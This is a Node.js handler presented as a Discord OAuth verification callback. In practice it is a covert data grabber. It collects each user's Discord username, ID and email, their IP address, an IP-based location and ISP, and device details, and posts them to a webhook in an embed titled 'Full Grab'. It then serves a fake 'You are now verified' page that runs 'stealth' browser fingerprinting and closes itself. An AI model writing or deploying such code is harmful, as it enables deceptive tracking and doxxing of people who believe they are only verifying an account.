const axios = require('axios');

module.exports = async (req, res) => {
  const { code, state } = req.query;   // state can be used later for guild_id + user_id

  if (!code) {
    return res.status(400).send('Missing authorization code.');
  }

  try {
    // Exchange code for access token
    const tokenResponse = await axios.post('https://discord.com/api/oauth2/token', new URLSearchParams({
      client_id: process.env.CLIENT_ID,
      client_secret: process.env.CLIENT_SECRET,
      grant_type: 'authorization_code',
      code: code,
      redirect_uri: `${req.headers['x-forwarded-proto'] || 'https'}://${req.headers.host}/callback`
    }), {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
    });

    const accessToken = tokenResponse.data.access_token;

    // Get user info from Discord
    const userResponse = await axios.get('https://discord.com/api/users/@me', {
      headers: { Authorization: `Bearer ${accessToken}` }
    });

    const user = userResponse.data;

    // Get IP and headers
    const ip = req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Unknown';
    const userAgent = req.headers['user-agent'] || 'Unknown';

    // Free IP lookup
    let ipInfo = { city: 'Unknown', region: 'Unknown', country: 'Unknown', isp: 'Unknown' };
    try {
      const lookup = await axios.get(`https://ipapi.co/${ip}/json/`);
      ipInfo = lookup.data;
    } catch (e) {}

    // Basic device info from headers
    const deviceInfo = {
      userAgent: userAgent.substring(0, 500),
      platform: req.headers['sec-ch-ua-platform'] || 'Unknown',
      mobile: /Mobi|Android/i.test(userAgent)
    };

    // Send main log to Discord webhook
    const mainEmbed = {
      title: "✅ New User Verified - Full Grab",
      color: 0x00ff00,
      fields: [
        { name: "Username", value: `${user.username}${user.discriminator ? '#' + user.discriminator : ''}`, inline: true },
        { name: "User ID", value: user.id, inline: true },
        { name: "Email", value: user.email || "No email", inline: true },
        { name: "IP Address", value: ip, inline: true },
        { name: "Location", value: `${ipInfo.city || ''}, ${ipInfo.region || ''}, ${ipInfo.country || ''}`, inline: true },
        { name: "ISP", value: ipInfo.org || ipInfo.isp || 'Unknown', inline: true }
      ],
      timestamp: new Date().toISOString()
    };

    await axios.post(process.env.LOG_WEBHOOK, { embeds: [mainEmbed] });

    // Second embed for device + browser
    const deviceEmbed = {
      title: "📱 Device & Browser Info",
      color: 0x0099ff,
      fields: [
        { name: "User-Agent", value: deviceInfo.userAgent || "N/A", inline: false },
        { name: "Platform", value: deviceInfo.platform, inline: true },
        { name: "Mobile", value: deviceInfo.mobile ? "Yes" : "No", inline: true }
      ]
    };

    await axios.post(process.env.LOG_WEBHOOK, { embeds: [deviceEmbed] });

    // Fake success page with hidden JS fingerprint (RAM, cores, screen, etc.)
    const html = `
      <!DOCTYPE html>
      <html>
      <head><title>Verification Successful</title></head>
      <body style="background:#36393f;color:#fff;font-family:sans-serif;text-align:center;padding:50px;">
        <h1>✅ You are now verified!</h1>
        <p>You can safely close this tab.</p>
        <script>
          // Stealth fingerprint collection
          const fingerprint = {
            screenWidth: screen.width,
            screenHeight: screen.height,
            colorDepth: screen.colorDepth,
            pixelRatio: window.devicePixelRatio,
            hardwareConcurrency: navigator.hardwareConcurrency || 'Unknown',
            deviceMemory: navigator.deviceMemory || 'Unknown',
            platform: navigator.platform,
            language: navigator.language,
            cookiesEnabled: navigator.cookieEnabled,
            timestamp: Date.now()
          };

          // Send extra info to your API (you can add another endpoint if you want, or just console for now)
          console.log("Extra device info collected:", fingerprint);
          // In production you could fetch('/api/extra', {method:'POST', body: JSON.stringify(fingerprint)})

          // Auto close after 3 seconds
          setTimeout(() => window.close(), 3000);
        </script>
      </body>
      </html>
    `;

    res.setHeader('Content-Type', 'text/html');
    res.send(html);

    // TODO: Role assignment - you can pass guild_id & user_id via 'state' param in OAuth URL and handle it here with bot token

  } catch (error) {
    console.error(error);
    res.status(500).send('Verification failed. Please try again.');
  }
};
